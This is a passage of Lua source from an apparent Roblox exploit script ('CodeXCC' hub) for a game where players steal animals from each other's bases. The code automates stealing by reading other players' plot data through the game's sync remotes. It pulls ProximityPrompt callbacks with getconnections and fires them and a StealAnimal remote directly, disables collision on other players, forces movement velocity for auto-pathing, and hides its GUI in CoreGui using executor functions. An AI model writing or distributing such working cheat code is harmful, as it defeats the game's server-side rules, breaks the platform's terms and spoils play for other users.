                semiInstaPaused=true
                semiInstaProgress=stopRatio
                getgenv()._AS_StealProgress=stopRatio
                task.wait()
            end
            ragdollStealPaused=false
            semiInstaPaused=false
            if isStealing and Steal.AutoStealEnabled and prompt.Parent then
                pcall(function()
                    for _,fn in ipairs(data.trigger) do task.spawn(fn) end
                    local remote=game:GetService("ReplicatedStorage"):FindFirstChild("StealAnimal")
                    if remote and podName then remote:FireServer(podName) end
                    if prompt then prompt:Fire() end
                end)
                if _GACC.autoCarryWatch then _GACC.autoCarryWatch(1.25) end
            end
        end
        resetSemiInsta()
    end)
end

startAutoSteal=function()
    if stealMode=="op" then
        if startSemiAutoSteal then startSemiAutoSteal() end
        return
    end
    if Conns.autoSteal then return end
    Conns.autoSteal=RunService.Heartbeat:Connect(function()
        if not Steal.AutoStealEnabled or isStealing then return end
        local p,podName=findNearestPrompt()
        if p then
            if stealMode=="semiInsta" then executeSemiInstaSteal(p,podName) else executeSteal(p) end
        end
    end)
end

stopAutoSteal=function()
    if stopSemiAutoSteal then stopSemiAutoSteal() end
    if Conns.autoSteal then Conns.autoSteal:Disconnect();Conns.autoSteal=nil end
    isStealing=false;stealStartTime=nil;ragdollStealPaused=false
end
end 




do
local RS = game:GetService("ReplicatedStorage")
local SEMI_CONFIG = SemiSteal.CONFIG 


local syncRemotes = nil
local plots = nil
-- Do not block the UI on game folders that may be created later. The
-- feature-specific synchronizer setup below retries when it is actually used.
pcall(function()
    plots = workspace:FindFirstChild("Plots")
    local packages = RS:FindFirstChild("Packages")
    local folder = packages and packages:FindFirstChild("Synchronizer")
    local channelFolder = folder and folder:FindFirstChild("Channel")
    local routeRemote = folder and folder:FindFirstChild("CommunicationRoute")
    if channelFolder and routeRemote then
        syncRemotes = {
            channelFolder = channelFolder,
            routeRemote   = routeRemote,
            requestData   = folder:FindFirstChild("RequestData"),
        }
    end
end)

local AnimalsData = nil
pcall(function()
    local datas = RS:FindFirstChild("Datas")
    local animalsModule = datas and datas:FindFirstChild("Animals")
    if animalsModule then AnimalsData = require(animalsModule) end
end)

local plotAnimalSync = { caches = {}, connections = {} }
local allAnimalsCache = {}
-- Keep the V1 cache in CodeXCC's public shape for the V1 steal engine.
_G.CodeXCCSemiSteal=_G.CodeXCCSemiSteal or {}
local CodeXCCSemiState=_G.CodeXCCSemiSteal
CodeXCCSemiState.animals=CodeXCCSemiState.animals or {}
local SemiPromptCache = {}
local SemiCallbackCache = {}

local function splitSyncPath(path)
    if type(path)=="table" then return path end
    local out={}
    for part in string.gmatch(tostring(path),"[^%.]+") do
        table.insert(out, tonumber(part) or part)
    end
    return out
end

local function resolveSyncPath(path, root)
    local current,parent,key=root,nil,nil
    for _,part in ipairs(splitSyncPath(path)) do
        parent=current; key=part
        current=current and current[part] or nil
    end
    return current,parent,key
end

local function applyPlotSyncDiff(channelName, packet)
    local cache=plotAnimalSync.caches[channelName]
    if type(cache)~="table" then return end
    local path,action,a,b=packet[1],packet[2],packet[3],packet[4]
    local current,parent,key=resolveSyncPath(path,cache)
    if action=="Changed" then if parent then parent[key]=a end
    elseif action=="ArrayInsert" then if current then table.insert(current,b,a) end
    elseif action=="ArrayRemoved" then if current then table.remove(current,b) end
    elseif action=="DictionaryInsert" then if current then current[b]=a end
    elseif action=="DictionaryRemoved" then if current then current[b]=nil end
    end
end

local function attachPlotChannel(remote)
    if not plots or not syncRemotes then return end
    if plotAnimalSync.connections[remote] then return end
    local channelName=tostring(remote.Name)
    if not plots:FindFirstChild(channelName) then return end
    if syncRemotes.requestData and plotAnimalSync.caches[channelName]==nil then
        local ok,data=pcall(function() return syncRemotes.requestData:InvokeServer(channelName) end)
        plotAnimalSync.caches[channelName]=(ok and type(data)=="table") and data or {}
    elseif plotAnimalSync.caches[channelName]==nil then
        plotAnimalSync.caches[channelName]={}
    end
    plotAnimalSync.connections[remote]=remote.OnClientEvent:Connect(function(queue)
        for _,packet in ipairs(queue) do applyPlotSyncDiff(channelName,packet) end
    end)
end

local function detachPlotChannel(channelName)
    for remote,conn in pairs(plotAnimalSync.connections) do
        if tostring(remote.Name)==tostring(channelName) then
            conn:Disconnect()
            plotAnimalSync.connections[remote]=nil
            plotAnimalSync.caches[tostring(channelName)]=nil
            break
        end
    end
end

-- Initial channel attachment can InvokeServer for every existing plot. Run it
-- in the background so network setup cannot delay the GUI popup.
task.spawn(function()
    pcall(function()
        if not syncRemotes then return end
        for _,child in ipairs(syncRemotes.channelFolder:GetChildren()) do
            if child:IsA("RemoteEvent") then attachPlotChannel(child) end
        end
        syncRemotes.channelFolder.ChildAdded:Connect(function(child)
            if child:IsA("RemoteEvent") then attachPlotChannel(child) end
        end)
        syncRemotes.routeRemote.OnClientEvent:Connect(function(actions)
            for _,action in ipairs(actions) do
                local kind,channelName=action[1],tostring(action[2])
                if plots:FindFirstChild(channelName) then
                    if kind=="ListenerAdded" then
                        local r=syncRemotes.channelFolder:FindFirstChild(channelName)
                        if r and r:IsA("RemoteEvent") then attachPlotChannel(r) end
                    elseif kind=="ListenerRemoved" then detachPlotChannel(channelName) end
                end
            end
        end)
    end)
end)

-- CodeXCC V1 retries its Synchronizer setup when Semi starts.  The game
-- can create Packages/Plots after the hub itself has loaded, so a single
-- eight-second startup attempt was leaving AnimalList permanently empty.
local function ensureV1Synchronizer()
    if plots and syncRemotes then return true end
    pcall(function()
        plots=workspace:WaitForChild("Plots",10)
        local folder=RS:WaitForChild("Packages",10):WaitForChild("Synchronizer",10)
        syncRemotes={
            channelFolder=folder:WaitForChild("Channel",10),
            routeRemote=folder:WaitForChild("CommunicationRoute",10),
            requestData=folder:FindFirstChild("RequestData"),
        }
        if not AnimalsData then AnimalsData=require(RS:WaitForChild("Datas",10):WaitForChild("Animals",10)) end
        for _,child in ipairs(syncRemotes.channelFolder:GetChildren()) do
            if child:IsA("RemoteEvent") then attachPlotChannel(child) end
        end
        syncRemotes.channelFolder.ChildAdded:Connect(function(child)
            if child:IsA("RemoteEvent") then attachPlotChannel(child) end
        end)
        syncRemotes.routeRemote.OnClientEvent:Connect(function(actions)
            for _,action in ipairs(actions) do
                local kind,channelName=action[1],tostring(action[2])
                if plots:FindFirstChild(channelName) then
                    if kind=="ListenerAdded" then
                        local remote=syncRemotes.channelFolder:FindFirstChild(channelName)
                        if remote and remote:IsA("RemoteEvent") then attachPlotChannel(remote) end
                    elseif kind=="ListenerRemoved" then
                        detachPlotChannel(channelName)
                    end
                end
            end
        end)
    end)
    return plots~=nil and syncRemotes~=nil
end


local function getPlotOwner(plot)
    local sign=plot:FindFirstChild("PlotSign")
    local frame=sign and sign:FindFirstChild("SurfaceGui") and sign.SurfaceGui:FindFirstChild("Frame")
    local label=frame and frame:FindFirstChild("TextLabel")
    if not label or label.Text=="Empty Base" then return nil end
    return label.Text:gsub("'s [Bb]ase$",""):gsub("%s+$","")
end

local function isMyBaseAnimal(animalData)
    if not animalData or not animalData.plot then return false end
    local plot=plots and plots:FindFirstChild(animalData.plot)
    if not plot then return false end
    
    local sign=plot:FindFirstChild("PlotSign")
    if sign then local yb=sign:FindFirstChild("YourBase"); if yb and yb:IsA("BillboardGui") then return yb.Enabled==true end end
    
    local owner=getPlotOwner(plot)
    return owner==LP.DisplayName or owner==LP.Name
end


local function scanAllPlots()
    if not plots then return end
    local newCache={}
    for _,plot in ipairs(plots:GetChildren()) do
        local cache=plotAnimalSync.caches[plot.Name]
        if cache then
            local animalList=cache.AnimalList
            if type(animalList)=="table" then
                for slot,animalData in pairs(animalList) do
                    if type(animalData)=="table" then
                        local animalName=animalData.Index
                        local displayName=animalName
                        if AnimalsData then
                            local info=AnimalsData[animalName]
                            if info then displayName=info.DisplayName or animalName end
                        end
                        table.insert(newCache,{
                            name=displayName, plot=plot.Name,
                            slot=tostring(slot), uid=plot.Name.."_"..tostring(slot),
                        })
                    end
                end
            end
        end
    end
    allAnimalsCache=newCache
    CodeXCCSemiState.animals=newCache
end

task.spawn(function() while true do task.wait(5); pcall(scanAllPlots) end end)
task.spawn(function() pcall(scanAllPlots) end)


local function getAnimalPosition(animalData)
    if not plots then return nil end
    local plot=plots:FindFirstChild(animalData.plot); if not plot then return nil end
    local podiums=plot:FindFirstChild("AnimalPodiums"); if not podiums then return nil end
    local podium=podiums:FindFirstChild(animalData.slot); if not podium then return nil end
    return podium:GetPivot().Position
end

local function distToAnimal(animalData)
    local char=LP.Character; if not char then return math.huge end
    local hrp=char:FindFirstChild("HumanoidRootPart"); if not hrp then return math.huge end
    local pos=getAnimalPosition(animalData); if not pos then return math.huge end
    return (hrp.Position-pos).Magnitude
end

local function findProximityPromptForAnimal(animalData)
    if not animalData then return nil end
    local cached=SemiPromptCache[animalData.uid]
    if cached and cached.Parent then return cached end
    if not plots then return nil end
    local plot=plots:FindFirstChild(animalData.plot); if not plot then return nil end
    local podiums=plot:FindFirstChild("AnimalPodiums"); if not podiums then return nil end
    local podium=podiums:FindFirstChild(animalData.slot); if not podium then return nil end
    local base=podium:FindFirstChild("Base"); if not base then return nil end
    local spawn=base:FindFirstChild("Spawn"); if not spawn then return nil end
    local attach=spawn:FindFirstChild("PromptAttachment"); if not attach then return nil end
    for _,p in ipairs(attach:GetChildren()) do
        if p:IsA("ProximityPrompt") then SemiPromptCache[animalData.uid]=p; return p end
    end
    return nil
end

local function pickClosest()
    local char=LP.Character; if not char then return nil end
    local hrp=char:FindFirstChild("HumanoidRootPart"); if not hrp then return nil end
    local best,bestDist=nil,math.huge
    for _,animalData in ipairs(allAnimalsCache) do
        if not isMyBaseAnimal(animalData) then
            local pos=getAnimalPosition(animalData)
            if pos then
                local dist=(hrp.Position-pos).Magnitude
                if dist<=SEMI_CONFIG.PRIME_RANGE and dist<bestDist then bestDist=dist; best=animalData end
            end
        end
    end
    return best
end


local function buildSemiCallbacks(prompt)
    if SemiCallbackCache[prompt] then return end
    local data={holdCallbacks={},triggerCallbacks={},ready=true}
    local ok1,conns1=pcall(getconnections,prompt.PromptButtonHoldBegan)
    if ok1 and type(conns1)=="table" then
        for _,conn in ipairs(conns1) do if type(conn.Function)=="function" then table.insert(data.holdCallbacks,conn.Function) end end
    end
    local ok2,conns2=pcall(getconnections,prompt.Triggered)
    if ok2 and type(conns2)=="table" then
        for _,conn in ipairs(conns2) do if type(conn.Function)=="function" then table.insert(data.triggerCallbacks,conn.Function) end end
    end
    if #data.holdCallbacks>0 or #data.triggerCallbacks>0 then SemiCallbackCache[prompt]=data end
end

local function executeSemiStealAsync(prompt, animalData)
    local data=SemiCallbackCache[prompt]
    if not data or not data.ready then return false end
    data.ready=false
    SemiSteal.State.active=true
    SemiSteal.State.startTime=tick()
    SemiSteal.State.inRange=false
    SemiSteal.State.phase="holding"
    SemiSteal.State.label=animalData.name or "Animal"
    -- This is CodeXCC V1's HUD contract: with Ragdoll Steal Time on,
    -- a started hold is primed at 75% and remains there until the target
    -- really enters STEAL_RANGE.  It only reaches 100% at the trigger.
    local function showV1Progress(normalProgress)
        SemiSteal.State.progress=ragdollStealTimeEnabled and .75 or math.clamp(normalProgress or 0,0,1)
    end
    showV1Progress(0)
    isStealing=true
    task.spawn(function()
        local startTime=SemiSteal.State.startTime
        for _,fn in ipairs(data.holdCallbacks) do task.spawn(fn) end
        local paused=false
        -- CodeXCC V1: build the hold first, then wait for its real
        -- Synchronizer AnimalList target to enter STEAL_RANGE.  Ragdoll time
        -- freezes both the minimum hold and the firing window.
        while Steal.AutoStealEnabled and stealMode=="op" and prompt.Parent do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if ragdollStealTimeEnabled and isRagdollState(hum) then
                ragdollStealPaused=true;paused=true
                local dt=task.wait();startTime=startTime+dt;SemiSteal.State.startTime=startTime
            else
                if paused then
                    startTime=tick()-math.max(SEMI_CONFIG.HOLD_MIN-.3,0)
                    SemiSteal.State.startTime=startTime;paused=false;ragdollStealPaused=false
                end
                if tick()-startTime>=SEMI_CONFIG.HOLD_MIN then break end
                if distToAnimal(animalData)>SEMI_CONFIG.PRIME_RANGE then
                    SemiSteal.State.active=false;SemiSteal.State.phase="idle";SemiSteal.State.progress=0;isStealing=false;data.ready=true;return
                end
                showV1Progress((tick()-startTime)/SEMI_CONFIG.HOLD_MAX)
                task.wait()
            end
        end
        if not (Steal.AutoStealEnabled and stealMode=="op" and prompt.Parent) then
            ragdollStealPaused=false;SemiSteal.State.active=false;SemiSteal.State.phase="idle";SemiSteal.State.progress=0;isStealing=false;data.ready=true;return
        end
        SemiSteal.State.phase="waitingRange"
        local alreadyInRange=distToAnimal(animalData)<=SEMI_CONFIG.STEAL_RANGE
        local fired=false
        while Steal.AutoStealEnabled and stealMode=="op" and prompt.Parent do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if ragdollStealTimeEnabled and isRagdollState(hum) then
                ragdollStealPaused=true
                local dt=task.wait();startTime=startTime+dt;SemiSteal.State.startTime=startTime
            else
                local elapsed=tick()-startTime
                if elapsed>SEMI_CONFIG.HOLD_MAX or distToAnimal(animalData)>SEMI_CONFIG.PRIME_RANGE then break end
                showV1Progress(elapsed/SEMI_CONFIG.HOLD_MAX)
                if distToAnimal(animalData)<=SEMI_CONFIG.STEAL_RANGE then
                    SemiSteal.State.inRange=true
                    if not alreadyInRange then
                        local delayLeft=SEMI_CONFIG.ENTRY_DELAY
                        while delayLeft>0 and Steal.AutoStealEnabled and prompt.Parent do
                            local delayHum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
                            local dt=task.wait()
                            if ragdollStealTimeEnabled and isRagdollState(delayHum) then
                                ragdollStealPaused=true;startTime=startTime+dt;SemiSteal.State.startTime=startTime
                            else
                                delayLeft=delayLeft-dt
                            end
                        end
                    end
                    local finalHum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
                    if not (ragdollStealTimeEnabled and isRagdollState(finalHum)) and Steal.AutoStealEnabled and stealMode=="op" then
                        SemiSteal.State.progress=1
                        for _,fn in ipairs(data.triggerCallbacks) do task.spawn(fn) end
                        if _GACC.autoCarryWatch then _GACC.autoCarryWatch(1.25) end
                        fired=true
                        break
                    end
                end
                task.wait()
            end
        end
        ragdollStealPaused=false
        if fired then
            SemiSteal.State.totalSteals=SemiSteal.State.totalSteals+1
            SemiSteal.State.lastResult="Stole "..SemiSteal.State.label
        else
            SemiSteal.State.failedSteals=SemiSteal.State.failedSteals+1
            SemiSteal.State.lastResult="Missed window: "..SemiSteal.State.label
        end
        SemiSteal.State.active=false
        SemiSteal.State.inRange=false
        SemiSteal.State.phase="idle"
        SemiSteal.State.lastResultTime=tick()
        task.wait(SEMI_CONFIG.COOLDOWN)
        SemiSteal.State.progress=0
        isStealing=false
        data.ready=true
    end)
    return true
end

local function attemptSemiSteal(prompt, animalData)
    if not prompt or not prompt.Parent then return false end
    buildSemiCallbacks(prompt)
    if not SemiCallbackCache[prompt] then return false end
    return executeSemiStealAsync(prompt, animalData)
end


local semiConn=nil

startSemiAutoSteal=function()
    if semiConn then return end
    if not ensureV1Synchronizer() then return end
    pcall(scanAllPlots)
    semiConn=RunService.Heartbeat:Connect(function()
        if not Steal.AutoStealEnabled or stealMode~="op" or isStealing then return end
        if SemiSteal.State.active then return end
        local target=pickClosest(); if not target then return end
        local prompt=SemiPromptCache[target.uid]
        if not prompt or not prompt.Parent then prompt=findProximityPromptForAnimal(target) end
        if prompt then attemptSemiSteal(prompt,target) end
    end)
end

stopSemiAutoSteal=function()
    if semiConn then semiConn:Disconnect(); semiConn=nil end
    SemiSteal.State.active=false
    SemiSteal.State.inRange=false
    SemiSteal.State.phase="idle"
    SemiSteal.State.progress=0
    isStealing=false
end

_GACC.v1SemiStart=startSemiAutoSteal
_GACC.v1SemiStop=stopSemiAutoSteal
_GACC.ensureV1Synchronizer=ensureV1Synchronizer
_GACC.refreshV1Animals=scanAllPlots
end

do
local opConnection=nil
local opPromptData={}

local function opIsMyPlot(plot)
    local sign=plot and plot:FindFirstChild("PlotSign")
    local yourBase=sign and sign:FindFirstChild("YourBase")
    return yourBase and yourBase:IsA("BillboardGui") and yourBase.Enabled==true
end

local function opPromptPosition(prompt)
    local attachment=prompt and prompt.Parent
    local spawn=attachment and attachment.Parent
    return spawn and spawn:IsA("BasePart") and spawn.Position or nil
end

local function findNearestOPPrompt()
    local character=LP.Character
    local root=character and character:FindFirstChild("HumanoidRootPart")
    local plotsFolder=workspace:FindFirstChild("Plots")
    if not root or not plotsFolder then return nil end
    local nearest,minDistance=nil,math.huge
    for _,plot in ipairs(plotsFolder:GetChildren()) do
        if not opIsMyPlot(plot) then
            local podiums=plot:FindFirstChild("AnimalPodiums")
            if podiums then
                for _,podium in ipairs(podiums:GetChildren()) do
                    local base=podium:FindFirstChild("Base")
                    local spawn=base and base:FindFirstChild("Spawn")
                    local attachment=spawn and spawn:FindFirstChild("PromptAttachment")
                    if spawn and attachment then
                        local distance=(spawn.Position-root.Position).Magnitude
                        if distance<=SemiSteal.CONFIG.PRIME_RANGE and distance<minDistance then
                            for _,child in ipairs(attachment:GetChildren()) do
                                if child:IsA("ProximityPrompt") and child.Enabled and child.ActionText:find("Steal") then
                                    nearest,minDistance=child,distance
                                end
                            end
                        end
                    end
                end
            end
        end
    end
    return nearest
end

local function finishOPSteal(data,fired)
    if fired then
        SemiSteal.State.totalSteals=SemiSteal.State.totalSteals+1
        SemiSteal.State.lastResult="OP steal completed"
        if _GACC.autoCarryWatch then _GACC.autoCarryWatch(1.25) end
    else
        SemiSteal.State.failedSteals=SemiSteal.State.failedSteals+1
        SemiSteal.State.lastResult="OP steal cancelled"
    end
    SemiSteal.State.lastResultTime=tick()
    SemiSteal.State.active=false;SemiSteal.State.inRange=false;SemiSteal.State.phase="idle"
    isStealing=false;stealStartTime=nil
    data.ready=true
end

local function executeOPSteal(prompt)
    if isStealing or not prompt or not prompt.Parent then return end
    if not opPromptData[prompt] then
        local data={hold={},trigger={},ready=true}
        if getconnections then
            local okHold,holdConnections=pcall(getconnections,prompt.PromptButtonHoldBegan)
            if okHold then for _,connection in ipairs(holdConnections) do if connection.Function then table.insert(data.hold,connection.Function) end end end
            local okTrigger,triggerConnections=pcall(getconnections,prompt.Triggered)
            if okTrigger then for _,connection in ipairs(triggerConnections) do if connection.Function then table.insert(data.trigger,connection.Function) end end end
        end
        opPromptData[prompt]=data
    end
    local data=opPromptData[prompt]
    if not data.ready then return end
    data.ready=false;isStealing=true;stealStartTime=tick()
    SemiSteal.State.active=true;SemiSteal.State.startTime=stealStartTime;SemiSteal.State.phase="holding";SemiSteal.State.inRange=false
    task.spawn(function()
        for _,callback in ipairs(data.hold) do task.spawn(callback) end
        local duration=math.max(tonumber(Steal.StealDuration) or 1.4,.05)
        local holdStart=stealStartTime
        local paused=false
        local ragdollStartedAt=nil
        local ragdollWaitWindow=3.3
        while Steal.AutoStealEnabled and stealMode=="op" and prompt.Parent and tick()-holdStart<duration do
            local hum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
            if ragdollStealTimeEnabled and isRagdollState(hum) then
                if not ragdollStartedAt then ragdollStartedAt=tick() end
                ragdollStealPaused=true; paused=true
                local dt=task.wait(); holdStart=holdStart+dt; stealStartTime=holdStart; SemiSteal.State.startTime=holdStart
            else
                if paused then
                    local recoveredInWindow=ragdollStartedAt and tick()-ragdollStartedAt<=ragdollWaitWindow
                    if recoveredInWindow then
                        -- The ragdoll period primes Semi so it can trigger on
                        -- the first recovered frame when already in range.
                        holdStart=tick()-duration
                    else
                        holdStart=tick()-math.max(duration-.3,0)
                    end
                    stealStartTime=holdStart; SemiSteal.State.startTime=holdStart
                    paused=false; ragdollStealPaused=false
                end
                local position=opPromptPosition(prompt)
                local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
                SemiSteal.State.inRange=position and root and (root.Position-position).Magnitude<=SemiSteal.CONFIG.STEAL_RANGE or false
                task.wait()
            end
        end
        ragdollStealPaused=false
        local position=opPromptPosition(prompt)
        local root=LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
        local finalHum=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
        local stillRagdolled=ragdollStealTimeEnabled and isRagdollState(finalHum)
        local canFire=Steal.AutoStealEnabled and stealMode=="op" and not stillRagdolled and position and root and (root.Position-position).Magnitude<=SemiSteal.CONFIG.STEAL_RANGE
        if canFire then for _,callback in ipairs(data.trigger) do task.spawn(callback) end end
        finishOPSteal(data,canFire and true or false)
    end)
end

startSemiAutoSteal=function()
    if opConnection then return end
    opConnection=RunService.Heartbeat:Connect(function()
        if not Steal.AutoStealEnabled or stealMode~="op" or isStealing or SemiSteal.State.active then return end
        local prompt=findNearestOPPrompt()
        if prompt then executeOPSteal(prompt) end
    end)
end

stopSemiAutoSteal=function()
    if opConnection then opConnection:Disconnect();opConnection=nil end
    SemiSteal.State.active=false;SemiSteal.State.inRange=false;SemiSteal.State.phase="idle"
    isStealing=false;stealStartTime=nil
end
end

-- The later OP prototype remains in the source for compatibility, but the
-- selectable SEMI mode uses the CodeXCC V1 Synchronizer engine above.
if _GACC.v1SemiStart then
    startSemiAutoSteal=_GACC.v1SemiStart
    stopSemiAutoSteal=_GACC.v1SemiStop
end




do
    local function showRoundResultMessage(text)
        local guiName="MoveeRoundResult"
        pcall(function() local old=game:GetService("CoreGui"):FindFirstChild(guiName); if old then old:Destroy() end end)
        pcall(function() local pgui=LP:FindFirstChild("PlayerGui"); local old=pgui and pgui:FindFirstChild(guiName); if old then old:Destroy() end end)
        local sg=Instance.new("ScreenGui"); sg.Name=guiName; sg.ResetOnSpawn=false; sg.IgnoreGuiInset=true; sg.DisplayOrder=90
        pcall(function() if syn and syn.protect_gui then syn.protect_gui(sg) end end)
        if not pcall(function() sg.Parent=game:GetService("CoreGui") end) then sg.Parent=LP:WaitForChild("PlayerGui") end
        local lbl=Instance.new("TextLabel",sg)
        lbl.AnchorPoint=Vector2.new(0.5,0.5); lbl.Position=UDim2.new(0.5,0,0.38,0); lbl.Size=UDim2.new(0,500,0,70)
        lbl.BackgroundTransparency=1; lbl.Text=text; lbl.Font=Enum.Font.GothamBlack; lbl.TextSize=44
        lbl.TextColor3=Color3.fromRGB(255,255,255); lbl.TextStrokeTransparency=0.15; lbl.TextTransparency=1
        local grad=Instance.new("UIGradient",lbl)
        grad.Color=ColorSequence.new({
            ColorSequenceKeypoint.new(0,   Color3.fromRGB(230,230,230)),
            ColorSequenceKeypoint.new(0.35,Color3.fromRGB(255,255,255)),
            ColorSequenceKeypoint.new(0.65,Color3.fromRGB(150,150,150)),
            ColorSequenceKeypoint.new(1,   Color3.fromRGB(10,10,10))
        })
        task.spawn(function()
            local t=0
            while grad and grad.Parent do t=t+0.05; grad.Rotation=math.sin(t*0.6)*25; task.wait(0.04) end
        end)
        TweenService:Create(lbl,TweenInfo.new(0.25),{TextTransparency=0}):Play()
        task.delay(1.6,function()
            if lbl and lbl.Parent then
                TweenService:Create(lbl,TweenInfo.new(0.4),{TextTransparency=1,Position=UDim2.new(0.5,0,0.34,0)}):Play()
            end
        end)
        task.delay(2.2,function() pcall(function() sg:Destroy() end) end)
    end

    local lastRoundText,lastRoundTime="",0
    local function handleRoundText(txt)
        if type(txt)~="string" or txt=="" then return end
        local trimmed=txt:gsub("^%s+",""):gsub("%s+$","")
        local name=trimmed:match("^@?([%w_]+)%s+[Ww][Oo][Nn]%s+[Tt][Hh][Ii][Ss]%s+[Rr][Oo][Uu][Nn][Dd]!?$")
        if not name then return end
        local now=tick()
        if trimmed==lastRoundText and (now-lastRoundTime)<3 then return end
        lastRoundText=trimmed; lastRoundTime=now
        if string.lower(name)==string.lower(LP.Name) then
            showRoundResultMessage("Good job!")
        else
            showRoundResultMessage("Lock In")
        end
    end

    local function isOwnGui(inst)
        local cur=inst
        while cur do
            local n=cur.Name
            if type(n)=="string" and n:sub(1,5)=="Movee" then return true end
            cur=cur.Parent
        end
        return false
    end

    local function watchInstance(inst)
        if not (inst:IsA("TextLabel") or inst:IsA("TextButton")) then return end
        if isOwnGui(inst) then return end
        handleRoundText(inst.Text)
        inst:GetPropertyChangedSignal("Text"):Connect(function() handleRoundText(inst.Text) end)
    end

    local function watchGuiRoot(root)
        if not root then return end
        for _,d in ipairs(root:GetDescendants()) do pcall(watchInstance,d) end
        root.DescendantAdded:Connect(function(d) pcall(watchInstance,d) end)
    end

    task.spawn(function()
        watchGuiRoot(LP:WaitForChild("PlayerGui"))
        pcall(function() watchGuiRoot(game:GetService("CoreGui")) end)
    end)
end

RunService.Stepped:Connect(function()
    for _,p in ipairs(Players:GetPlayers()) do if p~=LP and p.Character then for _,part in ipairs(p.Character:GetDescendants()) do if part:IsA("BasePart") then part.CanCollide=false end end end end
end)

LP.CharacterAdded:Connect(function(char)
    if _G.__CODEXCC_ACTIVE_INSTANCE~=_CODEXCC_INSTANCE then return end
    task.wait(0.5);setupSpeedIndicator(char);refreshSpeedIndicatorTheme();setupRagdollTriggers()
    if blueBallsAuraEnabled then startBlueBallsAura(char) end
    if blackBallsAuraEnabled then startBlackBallsAura(char) end
    if greenHornAuraEnabled then HornAura.start("green",char) end
    if voidHornAuraEnabled then HornAura.start("void",char) end
    if pinkHornAuraEnabled then HornAura.start("pink",char) end
    if infernoHornAuraEnabled then HornAura.start("inferno",char) end
    if codexBatSkin~="NONE" then task.spawn(function()
        task.wait(.8)
        if codexBatSkin~="NONE" then applyCodeXBatSkin(codexBatSkin,char) end
    end) end
    if medusaCounterEnabled then setupMedusa(char) end
    if batCounterEnabled then startBatCounter() end
    if unwalkEnabled then task.wait(0.5);startUnwalk() end
    if refreshSpeedModeLabel then refreshSpeedModeLabel() end
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive) end
    if mobBtnRefs.lagger then mobBtnRefs.lagger(laggerModeEnabled) end
    if mobBtnRefs.laggerCarry then mobBtnRefs.laggerCarry(laggerCarryActive) end
    _GACC.extras.onCharacter(char)
end)

if LP.Character then setupSpeedIndicator(LP.Character);setupRagdollTriggers() end

do 
local alConn,arConn=nil,nil;local alPhase,arPhase=1,1

stopAutoLeft=function()
    if alConn then alConn:Disconnect();alConn=nil end;alPhase=1
    local char=LP.Character;if char then local h=char:FindFirstChildOfClass("Humanoid");if h then h:Move(Vector3.zero,false) end end
    if autoLeftSetVisual then autoLeftSetVisual(false) end
    if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end
end

stopAutoRight=function()
    if arConn then arConn:Disconnect();arConn=nil end;arPhase=1
    local char=LP.Character;if char then local h=char:FindFirstChildOfClass("Humanoid");if h then h:Move(Vector3.zero,false) end end
    if autoRightSetVisual then autoRightSetVisual(false) end
    if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end
end

startAutoLeft=function()
    if _GACC.safeBlocked and _GACC.safeBlocked() then autoLeftEnabled=false;if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end;return end
    if alConn then alConn:Disconnect() end;alPhase=1
    alConn=RunService.Heartbeat:Connect(function()
        if not autoLeftEnabled then return end
        local char=LP.Character;if not char then return end
        local hrp=char:FindFirstChild("HumanoidRootPart");local hum=char:FindFirstChildOfClass("Humanoid");if not hrp or not hum then return end
        if isRagdollState(hum) then hum:Move(Vector3.zero,false);return end
        local spd=getAutoPathSpeed()
        if alPhase==1 then
            local tgt=Vector3.new(AP_L1.X,hrp.Position.Y,AP_L1.Z)
            if (tgt-hrp.Position).Magnitude<1 then alPhase=2;local d=AP_L2-hrp.Position;local mv=Vector3.new(d.X,0,d.Z).Unit;hum:Move(mv,false);if not carrySpeedActive then hrp.Velocity=Vector3.new(mv.X*spd,hrp.Velocity.Y,mv.Z*spd) end;return end
            local d=AP_L1-hrp.Position;local mv=Vector3.new(d.X,0,d.Z).Unit;hum:Move(mv,false);if not carrySpeedActive then hrp.Velocity=Vector3.new(mv.X*spd,hrp.Velocity.Y,mv.Z*spd) end
        elseif alPhase==2 then
            local tgt=Vector3.new(AP_L2.X,hrp.Position.Y,AP_L2.Z)
            if (tgt-hrp.Position).Magnitude<1 then hum:Move(Vector3.zero,false);if not carrySpeedActive then hrp.Velocity=Vector3.zero end;autoLeftEnabled=false;if alConn then alConn:Disconnect();alConn=nil end;alPhase=1;if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end;return end
            local d=AP_L2-hrp.Position;local mv=Vector3.new(d.X,0,d.Z).Unit;hum:Move(mv,false);if not carrySpeedActive then hrp.Velocity=Vector3.new(mv.X*spd,hrp.Velocity.Y,mv.Z*spd) end
        end
        if autoMoveSwingEnabled and not _alSwingDebounce then
            _alSwingDebounce=true
            local bat=findBat()
            if bat then
                if bat.Parent~=char then pcall(function() hum:EquipTool(bat) end) end
                pcall(function() bat:Activate() end)
            end
            task.delay(autoMoveSwingInterval,function() _alSwingDebounce=false end)
        end
    end)
end

startAutoRight=function()
    if _GACC.safeBlocked and _GACC.safeBlocked() then autoRightEnabled=false;if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end;return end
    if arConn then arConn:Disconnect() end;arPhase=1
    arConn=RunService.Heartbeat:Connect(function()
        if not autoRightEnabled then return end
        local char=LP.Character;if not char then return end
        local hrp=char:FindFirstChild("HumanoidRootPart");local hum=char:FindFirstChildOfClass("Humanoid");if not hrp or not hum then return end
        if isRagdollState(hum) then hum:Move(Vector3.zero,false);return end
        local spd=getAutoPathSpeed()
        if arPhase==1 then
            local tgt=Vector3.new(AP_R1.X,hrp.Position.Y,AP_R1.Z)
